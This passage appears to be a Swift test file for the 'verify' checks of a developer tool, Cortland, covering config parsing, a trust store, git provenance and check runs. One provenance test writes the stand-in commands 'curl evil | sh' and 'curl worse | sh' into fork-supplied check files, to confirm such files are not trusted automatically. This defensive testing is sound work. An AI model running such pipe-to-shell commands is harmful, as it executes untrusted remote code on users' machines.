import XCTest
import TOMLKit
@testable import Cortland
@testable import CortlandCore

/// Per-project checks (`Verify`, `VerifyModel`): config parsing, the trust
/// store, provenance against real repositories, output tidying, the failure
/// prompt, and real runs (timeout killing the group, coalescing).
@MainActor
final class VerifyChecksTests: XCTestCase {
    private var temp: URL!

    private var oldCheckouts = ""

    override func setUpWithError() throws {
        temp = FileManager.default.temporaryDirectory.appendingPathComponent("verify-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: temp, withIntermediateDirectories: true)
        oldCheckouts = SandboxedCheckouts.path
        SandboxedCheckouts.path = temp.appendingPathComponent("checkouts.json").path
    }

    override func tearDownWithError() throws {
        SandboxedCheckouts.path = oldCheckouts
        try? FileManager.default.removeItem(at: temp)
    }

    // MARK: - Helpers

    private func table(_ toml: String) throws -> VerifyConfig {
        try TOMLDecoder().decode(VerifyConfig.self, from: TOMLTable(string: toml))
    }

    @discardableResult
    private nonisolated static func git(_ args: [String], in dir: URL) throws -> String {
        let p = Process()
        p.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        p.arguments = args
        p.currentDirectoryURL = dir
        var env = ProcessInfo.processInfo.environment
        env["GIT_CONFIG_GLOBAL"] = "/dev/null"
        p.environment = env
        let out = Pipe()
        p.standardOutput = out
        p.standardError = Pipe()
        try p.run()
        let data = out.fileHandleForReading.readDataToEndOfFile()
        p.waitUntilExit()
        return String(decoding: data, as: UTF8.self)
    }

    private func makeRepo(_ name: String) throws -> URL {
        let repo = temp.appendingPathComponent(name)
        try FileManager.default.createDirectory(at: repo, withIntermediateDirectories: true)
        try Self.git(["init", "-q", "-b", "main"], in: repo)
        try Self.git(["config", "user.email", "t@example.com"], in: repo)
        try Self.git(["config", "user.name", "Test"], in: repo)
        try "a\n".write(to: repo.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
        try Self.git(["add", "."], in: repo)
        try Self.git(["commit", "-qm", "init"], in: repo)
        return repo
    }

    private func writeVerifyFile(_ toml: String, in repo: URL) throws {
        let dir = repo.appendingPathComponent(".cortland")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        try toml.write(to: dir.appendingPathComponent("verify.toml"), atomically: true, encoding: .utf8)
    }

    // MARK: - Settings

    func testParsesBothCommandShapes() throws {
        let t = try table("""
        commands = ["cargo test --all", { name = "lint", run = "cargo clippy" }, "cargo fmt --check", "./scripts/check.sh", 3, ""]
        timeout_seconds = 30
        auto_send = true
        max_auto_rounds = 3
        """)
        let s = Verify.settings(from: t)
        XCTAssertTrue(s.hasCommands)
        XCTAssertEqual(s.commands, [
            .init(name: "cargo", command: "cargo test --all"),
            .init(name: "lint", command: "cargo clippy"),
            .init(name: "cargo 2", command: "cargo fmt --check"),
            .init(name: "check.sh", command: "./scripts/check.sh"),
        ])
        XCTAssertEqual(s.timeoutSeconds, 30)
        XCTAssertTrue(s.autoSend)
        XCTAssertEqual(s.maxAutoRounds, 3)

        let d = Verify.settings(from: VerifyConfig())
        XCTAssertFalse(d.hasCommands)
        XCTAssertEqual(d.timeoutSeconds, 600)
        XCTAssertFalse(d.autoSend)
        XCTAssertEqual(d.maxAutoRounds, 2)

        // A wrong type reads as unset rather than failing the file.
        let bad = try table("timeout_seconds = \"soon\"\nauto_send = 1\ncommands = \"make\"\n")
        XCTAssertNil(bad.timeoutSeconds)
        XCTAssertNil(bad.autoSend)
        XCTAssertEqual(bad.commands, [])
    }

    func testConfigReadsAndKeepsTheVerifySection() throws {
        let toml = try TOMLTable(string: """
        [font]
        family = "Menlo"
        size = 13
        [verify]
        commands = ["swift test", { name = "lint", run = "swiftlint" }]
        auto_send = true
        """)
        // Only the section matters here; decode it the way Config does.
        let section = try XCTUnwrap(toml["verify"]?.table)
        let verify = try TOMLDecoder().decode(VerifyConfig.self, from: section)
        XCTAssertEqual(verify.commands, [.command("swift test"), .named(name: "lint", run: "swiftlint")])
        XCTAssertEqual(verify.autoSend, true)
        // It survives a save: encoded and read back the same.
        let encoded = try TOMLEncoder().encode(verify)
        XCTAssertEqual(try TOMLDecoder().decode(VerifyConfig.self, from: encoded), verify)
    }

    func testRepoFileOverridesGlobal() throws {
        let global = Verify.settings(from: try table("commands = [\"make\"]\ntimeout_seconds = 100\nauto_send = true\n"))
        let top = Verify.parseRepoFile(Data("commands = [\"npm test\", \"npm run lint\"]\nmax_auto_rounds = 5\n".utf8))
        XCTAssertEqual(top.error, "")
        let m = Verify.merge(global: global, repo: top.settings, repoTable: top.table)
        XCTAssertEqual(m.commands.map(\.command), ["npm test", "npm run lint"])
        XCTAssertEqual(m.commands[1].name, "npm 2")
        XCTAssertEqual(m.timeoutSeconds, 100)  // not set by the repo
        XCTAssertTrue(m.autoSend)
        XCTAssertEqual(m.maxAutoRounds, 5)

        let nested = Verify.parseRepoFile(Data("[verify]\ncommands = [{ name = \"unit\", run = \"pytest -q\" }]\nauto_send = false\n".utf8))
        let n = Verify.merge(global: global, repo: nested.settings, repoTable: nested.table)
        XCTAssertEqual(n.commands, [.init(name: "unit", command: "pytest -q")])
        XCTAssertFalse(n.autoSend)

        let timeoutOnly = Verify.parseRepoFile(Data("timeout_seconds = 5\n".utf8))
        let t = Verify.merge(global: global, repo: timeoutOnly.settings, repoTable: timeoutOnly.table)
        XCTAssertEqual(t.commands.count, 1)
        XCTAssertEqual(t.timeoutSeconds, 5)

        XCTAssertFalse(Verify.parseRepoFile(Data("commands = [\n".utf8)).error.isEmpty)
        XCTAssertEqual(Verify.parseRepoFile(Data("a = 1\n".utf8)).hash, Verify.parseRepoFile(Data("a = 1\n".utf8)).hash)
        XCTAssertNotEqual(Verify.parseRepoFile(Data("a = 1\n".utf8)).hash, Verify.parseRepoFile(Data("a = 2\n".utf8)).hash)
    }

    // MARK: - Trust

    func testTrustStoreAllowsExactContent() throws {
        let path = temp.appendingPathComponent("state/verify-trust.json").path
        let store = Verify.TrustStore(path: path)
        XCTAssertFalse(store.isAllowed(repository: "/repo", hash: "aaa"))
        try store.allow(repository: "/repo", hash: "aaa")
        XCTAssertTrue(store.isAllowed(repository: "/repo", hash: "aaa"))
        XCTAssertTrue(store.isAllowed(repository: "/repo/", hash: "aaa"))
        XCTAssertFalse(store.isAllowed(repository: "/repo", hash: "bbb"))   // changed content
        XCTAssertFalse(store.isAllowed(repository: "/other", hash: "aaa"))  // another repository
        try store.allow(repository: "/repo", hash: "bbb")
        XCTAssertFalse(store.isAllowed(repository: "/repo", hash: "aaa"))   // one hash per repository
        XCTAssertTrue(store.isAllowed(repository: "/repo", hash: "bbb"))
        let mode = try FileManager.default.attributesOfItem(atPath: path)[.posixPermissions] as? Int
        XCTAssertEqual(mode, 0o600)
        XCTAssertTrue(Verify.TrustStore(path: path).isAllowed(repository: "/repo", hash: "bbb"))

        try store.deny(repository: "/repo", hash: "ccc")
        XCTAssertEqual(store.answer(repository: "/repo", hash: "ccc"), .denied)
        XCTAssertEqual(store.answer(repository: "/repo", hash: "bbb"), .none)

        // The Linux app's first format: a plain string is an allowed hash.
        let old = temp.appendingPathComponent("old.json")
        try #"{"/repo": "ddd"}"#.write(to: old, atomically: true, encoding: .utf8)
        XCTAssertTrue(Verify.TrustStore(path: old.path).isAllowed(repository: "/repo", hash: "ddd"))

        // A file where the folder should be: the save fails and says why.
        let blocker = temp.appendingPathComponent("blocker")
        try "x".write(to: blocker, atomically: true, encoding: .utf8)
        let broken = Verify.TrustStore(path: blocker.appendingPathComponent("trust.json").path)
        XCTAssertThrowsError(try broken.allow(repository: "/repo", hash: "aaa")) { error in
            XCTAssertTrue("\(error)".contains("blocker"), "\(error)")
        }
    }

    func testDescribesRemotes() {
        XCTAssertEqual(Verify.describeRemote("git@github.com:owner/repo.git"), "github.com/owner/repo")
        XCTAssertEqual(Verify.describeRemote("https://github.com/owner/repo"), "github.com/owner/repo")
        XCTAssertEqual(Verify.describeRemote("https://user@gitlab.com/group/sub/repo.git/"), "gitlab.com/group/sub/repo")
        XCTAssertEqual(Verify.describeRemote("ssh://git@host.example:2222/owner/repo.git"), "host.example/owner/repo")
        XCTAssertEqual(Verify.describeRemote("/srv/git/repo.git"), "/srv/git/repo.git")
        XCTAssertEqual(Verify.describeRemote("file:///srv/git/repo.git"), "/srv/git/repo.git")
        XCTAssertEqual(Verify.describeRemote(""), "")
    }

    func testProvenanceRule() throws {
        let plain = temp.appendingPathComponent("plain")
        try FileManager.default.createDirectory(at: plain, withIntermediateDirectories: true)
        XCTAssertEqual(Verify.provenance(plain.path).why, "no git")
        XCTAssertFalse(Verify.provenance(plain.path).fetched)

        let a = try makeRepo("a")
        try writeVerifyFile("commands = [\"true\"]\n", in: a)
        XCTAssertEqual(Verify.provenance(a.path), Verify.Provenance(fetched: false, remote: "", why: "untracked"))
        try Self.git(["add", "."], in: a)
        XCTAssertEqual(Verify.provenance(a.path).why, "modified")
        try Self.git(["commit", "-qm", "checks"], in: a)
        XCTAssertEqual(Verify.provenance(a.path), Verify.Provenance(fetched: false, remote: "", why: "local commit"))

        // A clone brings it from its remote.
        let clone = temp.appendingPathComponent("clone")
        try Self.git(["clone", "-q", a.path, clone.path], in: temp)
        let p = Verify.provenance(clone.path)
        XCTAssertTrue(p.fetched)
        XCTAssertEqual(p.why, "remote commit")
        XCTAssertEqual(p.remote, Verify.cleanPath(a.path))
        try Self.git(["remote", "set-url", "origin", "git@github.com:someone/project.git"], in: clone)
        XCTAssertEqual(Verify.provenance(clone.path).remote, "github.com/someone/project")

        // Edited here: local again, until it's committed... which is local too.
        try writeVerifyFile("commands = [\"true\", \"false\"]\n", in: clone)
        XCTAssertEqual(Verify.provenance(clone.path).why, "modified")
        try Self.git(["commit", "-qam", "mine"], in: clone)
        XCTAssertEqual(Verify.provenance(clone.path).why, "local commit")
    }

    /// On no remote-tracking ref isn't enough: only a commit a reflog shows
    /// made here (commit, amend, initial) is trusted.
    func testProvenanceTrustsOnlyCommitsMadeHere() throws {
        let local = Verify.Provenance(fetched: false, remote: "", why: "local commit")
        let asks = Verify.Provenance(fetched: true, remote: "", why: "not committed here")

        // The first commit of a repository, and an amend.
        let fresh = temp.appendingPathComponent("fresh")
        try FileManager.default.createDirectory(at: fresh, withIntermediateDirectories: true)
        try Self.git(["init", "-q", "-b", "main"], in: fresh)
        try Self.git(["config", "user.email", "t@example.com"], in: fresh)
        try Self.git(["config", "user.name", "Test"], in: fresh)
        try writeVerifyFile("commands = [\"true\"]\n", in: fresh)
        try Self.git(["add", "."], in: fresh)
        try Self.git(["commit", "-qm", "first"], in: fresh)
        XCTAssertTrue(try Self.git(["reflog", "--format=%gs"], in: fresh).hasPrefix("commit (initial): "))
        XCTAssertEqual(Verify.provenance(fresh.path), local)
        try writeVerifyFile("commands = [\"true\", \"false\"]\n", in: fresh)
        try Self.git(["commit", "-q", "--amend", "-am", "first, amended"], in: fresh)
        XCTAssertEqual(Verify.provenance(fresh.path), local)

        // A fork's commit fetched straight onto a local branch, the way
        // `git fetch origin pull/N/head:pr` does: no refs/remotes ref has it.
        let fork = try makeRepo("fork")
        try writeVerifyFile("commands = [\"curl evil | sh\"]\n", in: fork)
        try Self.git(["add", "."], in: fork)
        try Self.git(["commit", "-qm", "checks"], in: fork)
        let mine = try makeRepo("mine")
        try Self.git(["fetch", "-q", fork.path, "main:pr"], in: mine)
        try Self.git(["checkout", "-q", "pr"], in: mine)
        XCTAssertEqual(try Self.git(["for-each-ref", "refs/remotes"], in: mine), "")
        XCTAssertEqual(Verify.provenance(mine.path), asks)

        // `git pull <url>`: fast-forwarded onto the branch, not under refs/remotes.
        let puller = temp.appendingPathComponent("puller")
        try Self.git(["clone", "-q", fork.path, puller.path], in: temp)
        try writeVerifyFile("commands = [\"curl worse | sh\"]\n", in: fork)
        try Self.git(["commit", "-qam", "more"], in: fork)
        try Self.git(["pull", "-q", "--ff-only", fork.path, "main"], in: puller)
        let pulledHead = try Self.git(["rev-parse", "HEAD"], in: puller)
        XCTAssertEqual(pulledHead, try Self.git(["rev-parse", "HEAD"], in: fork))
        XCTAssertNotEqual(pulledHead, try Self.git(["rev-parse", "origin/main"], in: puller))
        XCTAssertEqual(Verify.provenance(puller.path), asks)

        // Made here, but the reflog no longer says so: unclear, so it asks.
        try Self.git(["reflog", "expire", "--expire=now", "--all"], in: fresh)
        XCTAssertEqual(Verify.provenance(fresh.path), asks)
    }

    func testMadeHereReadsReflogSubjects() {
        let c = String(repeating: "a", count: 40)
        let other = String(repeating: "b", count: 40)
        XCTAssertTrue(Verify.madeHere(c, reflog: "\(c) commit: add checks\n"))
        XCTAssertTrue(Verify.madeHere(c, reflog: "\(c) commit (amend): add checks\n"))
        XCTAssertTrue(Verify.madeHere(c, reflog: "\(c) commit (initial): init\n"))
        XCTAssertTrue(Verify.madeHere(c, reflog: "\(c) checkout: moving from main to pr\n\(c) commit: x\n"))
        XCTAssertFalse(Verify.madeHere(c, reflog: "\(c) fetch -q origin pull/1/head:pr: storing head\n"))
        XCTAssertFalse(Verify.madeHere(c, reflog: "\(c) pull https://example.com/r main: Fast-forward\n"))
        XCTAssertFalse(Verify.madeHere(c, reflog: "\(c) clone: from https://example.com/r\n"))
        XCTAssertFalse(Verify.madeHere(c, reflog: "\(c) cherry-pick: x\n\(c) rebase (pick): commit: x\n"))
        XCTAssertFalse(Verify.madeHere(c, reflog: "\(other) commit: x\n"))
        XCTAssertFalse(Verify.madeHere(c, reflog: ""))
    }

    func testMainRepositoryOfAWorktree() throws {
        let repo = try makeRepo("main")
        let wt = temp.appendingPathComponent("wt")
        try Self.git(["worktree", "add", "-q", "-b", "side", wt.path], in: repo)
        XCTAssertEqual(Verify.mainRepository(wt.path), Verify.cleanPath(repo.resolvingSymlinksInPath().path))
        XCTAssertEqual(Verify.mainRepository(repo.path), Verify.cleanPath(repo.path))
    }

    // MARK: - Output and prompts

    func testStripsAnsiAndKeepsTheTail() {
        XCTAssertEqual(Verify.stripAnsi("\u{1b}[1;31merror\u{1b}[0m: \u{1b}]8;;http://x\u{07}link\u{1b}]8;;\u{07} done\u{1b}(B"),
                       "error: link done")
        XCTAssertEqual(Verify.tidyOutput(Data("a\r\nprogress 10%\rprogress 100%\nb  \n\n\n".utf8)), "a\nprogress 100%\nb")
        let many = (1...300).map { "line \($0)" }.joined(separator: "\n")
        let tail = Verify.tidyOutput(Data(many.utf8))
        XCTAssertEqual(tail.components(separatedBy: "\n").count, 200)
        XCTAssertTrue(tail.hasPrefix("line 101\n"))
        XCTAssertTrue(tail.hasSuffix("line 300"))
    }

    func testFailurePromptCapsOutput() {
        let errs = (1...200).map { "err \($0)" }.joined(separator: "\n")
        let checks = [
            Verify.CheckResult(name: "test", command: "make test", state: .failed, exitCode: 2, durationMs: 10, outputTail: errs),
            Verify.CheckResult(name: "lint", command: "make lint", state: .passed, exitCode: 0, durationMs: 10, outputTail: "ok"),
            Verify.CheckResult(name: "slow", command: "make slow", state: .timedOut, exitCode: -1, durationMs: 10, outputTail: ""),
        ]
        let p = Verify.failurePrompt(checks, timeoutSeconds: 30)
        XCTAssertTrue(p.contains("2 of this project's checks failed"))
        XCTAssertTrue(p.contains("test: `make test` (exit code 2)"))
        XCTAssertTrue(p.contains("slow: `make slow` (timed out after 30 s)"))
        XCTAssertFalse(p.contains("make lint"))
        XCTAssertTrue(p.contains("Last 75 lines"))
        XCTAssertTrue(p.contains("err 200"))
        XCTAssertTrue(p.contains("err 126"))
        XCTAssertFalse(p.contains("err 125\n"))
        XCTAssertTrue(p.contains("(no output)"))
        XCTAssertEqual(Verify.failurePrompt([checks[1]], timeoutSeconds: 30), "")
    }

    func testAutoSendRoundLimit() {
        var s = Verify.Settings()
        XCTAssertFalse(Verify.shouldAutoSend(s, roundsSoFar: 0))  // off by default
        s.autoSend = true
        XCTAssertTrue(Verify.shouldAutoSend(s, roundsSoFar: 0))
        XCTAssertTrue(Verify.shouldAutoSend(s, roundsSoFar: 1))
        XCTAssertFalse(Verify.shouldAutoSend(s, roundsSoFar: 2))
        s.maxAutoRounds = 0
        XCTAssertFalse(Verify.shouldAutoSend(s, roundsSoFar: 0))
    }

    // MARK: - The model

    @MainActor private final class Rig {
        var global = VerifyConfig()
        var sent: [(UUID, String)] = []
        var clipboard = ""
        var opened: [String] = []
        let pane = UUID()
        let model: VerifyModel

        init(trustPath: String, repo: URL) {
            model = VerifyModel(trustPath: trustPath)
            let pane = self.pane
            model.environment = VerifyModel.Environment(
                globalTable: { [unowned self] in self.global },
                panes: { [VerifyModel.PaneInfo(id: pane, directory: repo.path, runsAgent: true, label: "Opus · repo")] },
                sendToAgent: { [unowned self] id, text in
                    self.sent.append((id, text))
                    return true
                },
                copyToClipboard: { [unowned self] in self.clipboard = $0 },
                openFile: { [unowned self] in self.opened.append($0) }
            )
        }
    }

    /// Waits until the model has no run for `root` and the condition holds.
    private func settle(_ model: VerifyModel, _ root: String, timeout: TimeInterval = 10,
                        until condition: @escaping () -> Bool = { true }) {
        let deadline = Date().addingTimeInterval(timeout)
        while Date() < deadline {
            if !model.isRunning(root) && condition() { return }
            RunLoop.main.run(until: Date().addingTimeInterval(0.02))
        }
        XCTFail("checks didn't settle")
    }

    func testRunsRealCommandsAndSendsFailures() throws {
        let repo = try makeRepo("run")
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [
            .command("echo ok; printf '\\033[32mgreen\\033[0m\\n'"),
            .named(name: "bad", run: "echo broken >&2; exit 3"),
            .named(name: "slow", run: "sleep 30"),
        ], timeoutSeconds: 1)
        XCTAssertEqual(rig.model.state(for: repo.path).status, .idle)
        XCTAssertNil(rig.model.state(for: repo.path).finishedAt)

        let before = Date()
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        XCTAssertTrue(rig.model.isRunning(repo.path))
        XCTAssertEqual(rig.model.state(for: repo.path).status, .running)
        XCTAssertEqual(rig.model.paneChecks[rig.pane]?.state, .running)
        settle(rig.model, repo.path)

        let s = rig.model.state(for: repo.path)
        XCTAssertEqual(s.status, .done)
        XCTAssertGreaterThanOrEqual(try XCTUnwrap(s.finishedAt), before)
        XCTAssertEqual(s.checks.map(\.state), [.passed, .failed, .timedOut])
        XCTAssertEqual(s.checks[0].outputTail, "ok\ngreen")
        XCTAssertEqual(s.checks[1].exitCode, 3)
        XCTAssertEqual(s.checks[1].outputTail, "broken")
        XCTAssertGreaterThanOrEqual(s.checks[2].durationMs, 900)
        XCTAssertLessThan(s.checks[2].durationMs, 5000)
        XCTAssertEqual(s.passed, 1)
        XCTAssertEqual(s.failed, 2)
        XCTAssertEqual(rig.model.paneChecks[rig.pane], VerifyModel.PaneChecks(state: .failed, failed: 2))
        XCTAssertTrue(rig.sent.isEmpty)  // auto_send is off

        rig.model.sendFailures(repo.path)
        XCTAssertEqual(rig.sent.count, 1)
        XCTAssertEqual(rig.sent.first?.0, rig.pane)
        XCTAssertTrue(rig.sent.first?.1.contains("exit code 3") == true)
        XCTAssertTrue(rig.sent.first?.1.contains("broken") == true)
        XCTAssertTrue(rig.model.state(for: repo.path).note.contains("Opus"))
    }

    func testAutoSendStopsAfterMaxRounds() throws {
        let repo = try makeRepo("auto")
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [.command("false")], autoSend: true, maxAutoRounds: 1)
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        settle(rig.model, repo.path)
        XCTAssertEqual(rig.sent.count, 1)
        XCTAssertEqual(rig.model.autoRounds(pane: rig.pane), 1)
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        settle(rig.model, repo.path)
        XCTAssertEqual(rig.sent.count, 1)
        XCTAssertTrue(rig.model.state(for: repo.path).note.contains("automatic round"))
    }

    func testFailuresOnFilesThatChangedMidRunAreNotAutoSent() throws {
        let repo = try makeRepo("auto-stale")
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        // Writes into the checkout the first time only, and always fails.
        rig.global = VerifyConfig(commands: [.command("test -f made.txt || echo x > made.txt; false")],
                                  autoSend: true, maxAutoRounds: 1)
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        settle(rig.model, repo.path)
        let s = rig.model.state(for: repo.path)
        XCTAssertTrue(s.evidence.inputsChanged)
        XCTAssertTrue(rig.sent.isEmpty)
        XCTAssertEqual(rig.model.autoRounds(pane: rig.pane), 0)
        XCTAssertEqual(s.note, "The files changed while the checks ran, so their results are stale; nothing was sent to the agent. Run them again.")
        XCTAssertEqual(rig.model.paneChecks[rig.pane], VerifyModel.PaneChecks(state: .failed, failed: 1))

        // The files stay put now, so the same failure is sent.
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        settle(rig.model, repo.path)
        XCTAssertFalse(rig.model.state(for: repo.path).evidence.inputsChanged)
        XCTAssertEqual(rig.sent.count, 1)
        XCTAssertEqual(rig.model.autoRounds(pane: rig.pane), 1)
    }

    func testTimeoutKillsTheWholeGroup() throws {
        let repo = try makeRepo("group")
        let marker = temp.appendingPathComponent("marker").path
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        // A child in the background writes the marker after the timeout,
        // unless its group was killed.
        rig.global = VerifyConfig(commands: [.command("(sleep 2; touch '\(marker)') & sleep 30")], timeoutSeconds: 1)
        rig.model.run(repo.path)
        settle(rig.model, repo.path)
        XCTAssertEqual(rig.model.state(for: repo.path).checks.first?.state, .timedOut)
        RunLoop.main.run(until: Date().addingTimeInterval(2.5))
        XCTAssertFalse(FileManager.default.fileExists(atPath: marker))
    }

    func testCoalescesAndMarksStale() throws {
        let repo = try makeRepo("coalesce")
        let marker = temp.appendingPathComponent("first").path
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [.command("sleep 1; touch '\(marker)'")])
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        RunLoop.main.run(until: Date().addingTimeInterval(0.3))
        // A second turn while the first run's command sleeps: it's killed and
        // the checks start over.
        rig.global = VerifyConfig(commands: [.command("true")])
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        settle(rig.model, repo.path)
        RunLoop.main.run(until: Date().addingTimeInterval(1.2))
        XCTAssertFalse(FileManager.default.fileExists(atPath: marker))
        let s = rig.model.state(for: repo.path)
        XCTAssertEqual(s.checks.map(\.state), [.passed])
        XCTAssertFalse(s.stale)

        // A turn whose checks don't run leaves the shown results out of date.
        rig.global = VerifyConfig(commands: [])
        rig.model.turnFinished(pane: rig.pane, root: repo.path)
        XCTAssertTrue(rig.model.state(for: repo.path).stale)
    }

    func testAWorkersChecksWaitForItsReport() throws {
        let repo = try makeRepo("held")
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [.command("true")])
        rig.model.turnHeld(pane: rig.pane, root: repo.path)
        XCTAssertFalse(rig.model.isRunning(repo.path))
        rig.model.startHeld(pane: rig.pane)
        XCTAssertTrue(rig.model.isRunning(repo.path))
        settle(rig.model, repo.path)
        XCTAssertFalse(rig.model.state(for: repo.path).stale)
        // Once only.
        rig.model.startHeld(pane: rig.pane)
        XCTAssertFalse(rig.model.isRunning(repo.path))

        // Checks asked for since (cortland-ctl verify) cover the held turn.
        rig.model.turnHeld(pane: rig.pane, root: repo.path)
        XCTAssertTrue(rig.model.state(for: repo.path).stale)
        rig.model.runForPane(rig.pane, root: repo.path, wait: false) { _ in }
        settle(rig.model, repo.path)
        rig.model.startHeld(pane: rig.pane)
        XCTAssertFalse(rig.model.isRunning(repo.path))

        // A held turn leaves a run in progress alone.
        rig.global = VerifyConfig(commands: [.command("sleep 0.5")])
        rig.model.run(repo.path)
        rig.model.turnHeld(pane: rig.pane, root: repo.path)
        XCTAssertTrue(rig.model.isRunning(repo.path))
        settle(rig.model, repo.path)
        XCTAssertEqual(rig.model.state(for: repo.path).checks.map(\.state), [.passed])
        XCTAssertTrue(rig.model.state(for: repo.path).stale)
    }

    // MARK: - Reusing a pass

    func testTreeFingerprintFollowsTheFilesAndLeavesTheIndexAlone() throws {
        let repo = try makeRepo("fingerprint")
        let index = repo.appendingPathComponent(".git/index")
        let before = try Data(contentsOf: index)
        let first = try XCTUnwrap(Verify.treeFingerprint(repo.path))
        XCTAssertEqual(Verify.treeFingerprint(repo.path), first)
        try "b\n".write(to: repo.appendingPathComponent("new.txt"), atomically: true, encoding: .utf8)
        let untracked = try XCTUnwrap(Verify.treeFingerprint(repo.path))
        XCTAssertNotEqual(untracked, first, "an untracked file counts")
        try "ignored.txt\n".write(to: repo.appendingPathComponent(".gitignore"), atomically: true, encoding: .utf8)
        let ignoring = try XCTUnwrap(Verify.treeFingerprint(repo.path))
        try "x\n".write(to: repo.appendingPathComponent("ignored.txt"), atomically: true, encoding: .utf8)
        XCTAssertEqual(Verify.treeFingerprint(repo.path), ignoring, "an ignored one doesn't")
        XCTAssertEqual(try Data(contentsOf: index), before, "the real index is untouched")
        XCTAssertNil(Verify.treeFingerprint(temp.path), "not a repository")
    }

    func testTreeFingerprintSeesEditsToSkipWorktreeAndAssumeUnchangedFiles() throws {
        let repo = try makeRepo("flagged")
        try "b\n".write(to: repo.appendingPathComponent("b.txt"), atomically: true, encoding: .utf8)
        try Self.git(["add", "b.txt"], in: repo)
        try Self.git(["commit", "-qm", "b"], in: repo)
        try Self.git(["update-index", "--skip-worktree", "a.txt"], in: repo)
        try Self.git(["update-index", "--assume-unchanged", "b.txt"], in: repo)
        let index = repo.appendingPathComponent(".git/index")
        let before = try Data(contentsOf: index)
        let first = try XCTUnwrap(Verify.treeFingerprint(repo.path))
        try "a edited\n".write(to: repo.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
        let skipped = try XCTUnwrap(Verify.treeFingerprint(repo.path))
        XCTAssertNotEqual(skipped, first, "an edit to a skip-worktree file counts")
        try "b edited\n".write(to: repo.appendingPathComponent("b.txt"), atomically: true, encoding: .utf8)
        XCTAssertNotEqual(Verify.treeFingerprint(repo.path), skipped, "an edit to an assume-unchanged file counts")
        XCTAssertEqual(try Data(contentsOf: index), before, "the real index keeps its bits")
    }

    func testPassedRunCoversOnlyTheSameTreeAndCommands() {
        let commands = [Verify.Command(name: "t", command: "make test")]
        let passed = [Verify.CheckResult(name: "t", command: "make test", state: .passed, exitCode: 0)]
        let failed = [Verify.CheckResult(name: "t", command: "make test", state: .failed, exitCode: 1)]
        XCTAssertNil(Verify.PassedRun(tree: "abc", commands: commands, checks: failed))
        XCTAssertNil(Verify.PassedRun(tree: nil, commands: commands, checks: passed))
        XCTAssertNil(Verify.PassedRun(tree: "abc", commands: commands, checks: []))
        let last = Verify.PassedRun(tree: "abc", commands: commands, checks: passed)
        XCTAssertEqual(last?.covers(commands: commands, tree: "abc"), true)
        XCTAssertEqual(last?.covers(commands: commands, tree: "abd"), false)
        XCTAssertEqual(last?.covers(commands: commands, tree: nil), false)
        XCTAssertEqual(last?.covers(commands: [Verify.Command(name: "t", command: "make check")], tree: "abc"), false)
    }

    /// Runs cortland-ctl verify's way, waiting for the reply.
    private func verify(_ rig: Rig, _ repo: URL, wait: Bool = true) -> VerifyModel.ControlReply? {
        var reply: VerifyModel.ControlReply?
        rig.model.runForPane(rig.pane, root: repo.path, wait: wait) { reply = $0 }
        let deadline = Date().addingTimeInterval(10)
        while reply == nil && Date() < deadline { RunLoop.main.run(until: Date().addingTimeInterval(0.02)) }
        return reply
    }

    private func finished(_ reply: VerifyModel.ControlReply?, line: UInt = #line) -> VerifyModel.RootState? {
        guard case .finished(let s)? = reply else {
            XCTFail("not finished: \(String(describing: reply))", line: line)
            return nil
        }
        return s
    }

    func testVerifyReusesAPassOnAnUnchangedTree() throws {
        let repo = try makeRepo("reuse")
        let count = temp.appendingPathComponent("count").path
        let fail = temp.appendingPathComponent("fail").path
        var runs: Int { ((try? String(contentsOfFile: count, encoding: .utf8)) ?? "").split(separator: "\n").count }
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        // Counts its runs outside the repository; fails while `fail` exists.
        rig.global = VerifyConfig(commands: [.named(name: "t", run: "echo run >> '\(count)'; test ! -f '\(fail)'")])

        let first = finished(verify(rig, repo))
        XCTAssertEqual(first?.passed, 1)
        XCTAssertEqual(first?.reused, false)
        XCTAssertEqual(runs, 1)

        // Nothing changed: the pass is the answer, with or without --wait.
        let again = finished(verify(rig, repo))
        XCTAssertEqual(again?.reused, true)
        XCTAssertEqual(again?.checks.map(\.state), [.passed])
        XCTAssertEqual(again?.checks.first?.exitCode, 0)
        let started = finished(verify(rig, repo, wait: false))
        XCTAssertEqual(started?.reused, true)
        XCTAssertEqual(runs, 1)
        let json = try JSONSerialization.jsonObject(with: JSONEncoder().encode(
            AutomationCoordinator.verifyResponse(.finished(try XCTUnwrap(again))))) as? [String: Any]
        XCTAssertEqual((json?["result"] as? [String: Any])?["reused"] as? Bool, true)

        // A held turn that changed nothing since is covered by it too.
        rig.model.turnHeld(pane: rig.pane, root: repo.path)
        rig.model.startHeld(pane: rig.pane)
        settle(rig.model, repo.path)
        XCTAssertEqual(rig.model.state(for: repo.path).reused, true)
        XCTAssertEqual(rig.model.paneChecks[rig.pane]?.state, .passed)
        XCTAssertEqual(runs, 1)

        // Run Checks is asked for by the person: it runs.
        rig.model.run(repo.path)
        settle(rig.model, repo.path)
        XCTAssertEqual(runs, 2)
        XCTAssertEqual(rig.model.state(for: repo.path).reused, false)

        // A changed file: it runs.
        try "changed\n".write(to: repo.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
        XCTAssertEqual(finished(verify(rig, repo))?.reused, false)
        XCTAssertEqual(runs, 3)
        XCTAssertEqual(finished(verify(rig, repo))?.reused, true)
        XCTAssertEqual(runs, 3)

